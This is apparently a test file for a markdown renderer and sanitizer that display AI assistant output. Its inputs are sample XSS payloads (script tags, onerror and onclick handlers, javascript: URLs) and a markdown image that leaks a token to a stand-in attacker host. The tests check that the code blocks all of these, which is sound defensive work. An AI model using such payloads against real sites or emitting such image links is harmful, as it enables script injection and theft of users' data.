import { describe, expect, it } from "vitest";
import { renderMarkdown, sanitize } from "./markdown";

function dom(html: string): HTMLElement {
  const root = document.createElement("div");
  // Test-only: inspect the sanitized output as a DOM.
  root.innerHTML = html; // eslint-disable-line no-restricted-properties
  return root;
}

function attributes(root: HTMLElement): string[] {
  return [...root.querySelectorAll("*")].flatMap((element) => [...element.attributes].map((attr) => attr.name));
}

describe("renderMarkdown (assistant output)", () => {
  it("escapes raw HTML instead of rendering it", () => {
    const root = dom(renderMarkdown('Hi <script>alert(1)</script> <b onclick="x()">bold</b> <img src=x onerror=alert(1)>'));
    expect(root.querySelector("script, b, img")).toBeNull();
    expect(root.textContent).toContain("<script>alert(1)</script>");
    expect(attributes(root).filter((name) => name.startsWith("on"))).toEqual([]);
  });

  it("drops javascript:, data: and vbscript: links", () => {
    for (const url of ["javascript:alert(1)", "JaVaScRiPt:alert(1)", "data:text/html,<script>x</script>", "vbscript:x"]) {
      const root = dom(renderMarkdown(`[click](${url}) <${url}>`));
      for (const link of root.querySelectorAll("a")) {
        expect(link.getAttribute("href") ?? "").not.toMatch(/^(javascript|data|vbscript):/i);
      }
    }
  });

  it("keeps http links and adds rel=noopener noreferrer", () => {
    const link = dom(renderMarkdown("[docs](https://example.com/a)")).querySelector("a");
    expect(link?.getAttribute("href")).toBe("https://example.com/a");
    expect(link?.getAttribute("rel")).toBe("noopener noreferrer");
    expect(link?.getAttribute("target")).toBe("_blank");
  });

  it("renders markdown images as text, never as <img>", () => {
    const root = dom(renderMarkdown("![secret](https://attacker.example/?q=token)"));
    expect(root.querySelector("img")).toBeNull();
    expect(root.textContent).toContain("https://attacker.example/?q=token");
  });

  it("renders code blocks with a language class", () => {
    const code = dom(renderMarkdown("```python\nprint('<b>')\n```")).querySelector("pre code");
    expect(code?.className).toBe("language-python");
    expect(code?.textContent).toBe("print('<b>')\n");
  });
});

describe("sanitize (second layer)", () => {
  it("strips script, event handlers, javascript: URLs, styles and forms", () => {
    const root = dom(
      sanitize(
        '<script>alert(1)</script><a href="javascript:alert(1)" onmouseover="x()">a</a>' +
          '<p style="color:red" onclick="y()">p</p><img src="https://x.example/i.png">' +
          '<form action="https://x.example"><input name="q"></form><iframe src="https://x.example"></iframe>' +
          '<svg><script>alert(1)</script></svg>',
      ),
    );
    expect(root.querySelector("script, img, form, input, iframe, svg, style")).toBeNull();
    expect(root.querySelector("a")?.hasAttribute("href")).toBe(false);
    expect(attributes(root).filter((name) => name.startsWith("on") || name === "style")).toEqual([]);
  });
});
